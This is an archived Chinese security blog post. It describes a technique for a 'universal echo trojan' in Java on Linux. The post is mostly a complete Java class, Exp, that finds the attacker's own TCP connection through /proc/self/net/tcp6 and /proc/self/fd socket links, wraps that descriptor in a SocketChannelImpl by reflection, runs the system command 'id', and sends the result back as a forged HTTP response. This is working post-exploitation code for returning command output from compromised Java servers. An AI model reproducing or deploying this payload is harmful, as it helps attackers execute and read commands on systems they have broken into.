---
title: java_linux通用回显马
author: N1ght
blog_name: N1ght
blog_url: https://www.n1ght.cn/
source_url: https://www.n1ght.cn/2025/08/21/java_linux%E9%80%9A%E7%94%A8%E5%9B%9E%E6%98%BE%E9%A9%AC
published_at: '2025-08-21'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- java
summary: 在LINUX环境下，可以通过文件描述符”/proc/self/fd/i”获取到网络连接，在java中我们可以直接通过文件描述符获取到一个Stream对象，对当前网络连接进行读写操作，可以釜底抽薪在根源上解决回显问题。 我们怎么获取到tcp6的连接
  获取到/proc/self/net/tcp6的inode 然后查看&#x
license: 版权归原作者所有
content_hash: sha256:12dd947b53db2087eedb98caa01e4f3899adcfb4158df31195e2c1eb25ef41a4
---

> **原文标题**：java_linux通用回显马
> **作者 / 博客**：N1ght（[N1ght](https://www.n1ght.cn/)）
> **原文链接**：<https://www.n1ght.cn/2025/08/21/java_linux%E9%80%9A%E7%94%A8%E5%9B%9E%E6%98%BE%E9%A9%AC>
> **发布日期**：2025-08-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

在LINUX环境下，可以通过文件描述符”/proc/self/fd/i”获取到网络连接，在java中我们可以直接通过文件描述符获取到一个Stream对象，对当前网络连接进行读写操作，可以釜底抽薪在根源上解决回显问题。

我们怎么获取到tcp6的连接

获取到/proc/self/net/tcp6的inode

然后查看/proc/self/fd下的所有文件的软链接

获取到inode匹配的最后一个的socket

获取到FileDescriptor的值，封装到SocketChannelImpl里面。

然后写入内容，当然你也可以关闭socket连接让后续不去写入

```java
package com.n1ght;

import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.nio.channels.spi.SelectorProvider;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.*;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class Exp {
    public Exp() throws Exception {
        List<String> canWriteList = new ArrayList<>();
        List<Integer> inodeList = new ArrayList<>();
        byte[] bytes = Files.readAllBytes(Paths.get("/proc/self/net/tcp6"));
        String tcp6 = new String(bytes);
        for (String line : tcp6.split("\n")) {
            String[] parts = line.trim().split("\\s+");
            if (parts.length >= 13) {
                String inode = parts[9];
                inodeList.add(Integer.parseInt(inode));
            }
        }
        File file = new File("/proc/self/fd");
        File[] files = file.listFiles();
        for (File f : files) {
            if (f.exists()) {
                try {
                    Path path1 = Files.readSymbolicLink(f.toPath());
                    if (f.canWrite()) {
                        Pattern pattern = Pattern.compile("socket:\\[(\\d+)]");
                        Matcher matcher = pattern.matcher(path1.toString());
                        if (matcher.find()) {
                            Integer inode = Integer.parseInt(matcher.group(1));
                            for (Integer integer : inodeList) {
                                if (Objects.equals(integer, inode)) {
                                    String path = f.getAbsolutePath();
                                    canWriteList.add(path.substring(path.indexOf("/fd/")).replaceAll("/fd/", ""));
                                }
                            }
                        }
                    }
                } catch (Exception e) {
                }
            }
        }
        Constructor<FileDescriptor> c = null;
        try {
            // 获取底层的 FileDescriptor
            c = FileDescriptor.class.getDeclaredConstructor(new Class[]{Integer.TYPE});
            c.setAccessible(true);
            Integer i = new Integer(canWriteList.get(canWriteList.size() - 1));
            FileDescriptor fileDescriptor = c.newInstance(i);
            Class<?> clazz = Class.forName("sun.nio.ch.SocketChannelImpl");
            Constructor<?> cons = clazz.getDeclaredConstructor(SelectorProvider.class, FileDescriptor.class, boolean.class);
            cons.setAccessible(true);

            SelectorProvider provider = SelectorProvider.provider();
            SocketChannel sc = (SocketChannel) cons.newInstance(provider, fileDescriptor, false);
            Field connectedField = sc.getClass().getDeclaredField("state");
            connectedField.setAccessible(true);
            connectedField.set(sc, 2);
            String ret =  file.getCanonicalPath()
                    + "/" + canWriteList.get(canWriteList.size() - 1) + ": " +
                    new Scanner(Runtime.getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next() + "\n";
//            String ret =  new Scanner(Runtime.getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next() + "\n";
            String header = "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-length:"+ret.length()+"\r\n\r\n"+ret;
            ByteBuffer buffer = ByteBuffer.wrap(header.getBytes());
            while (buffer.hasRemaining()) {
                sc.write(buffer);
            }
        } catch (Exception e) {
            throw new RuntimeException(e);
        }

    }

}
```
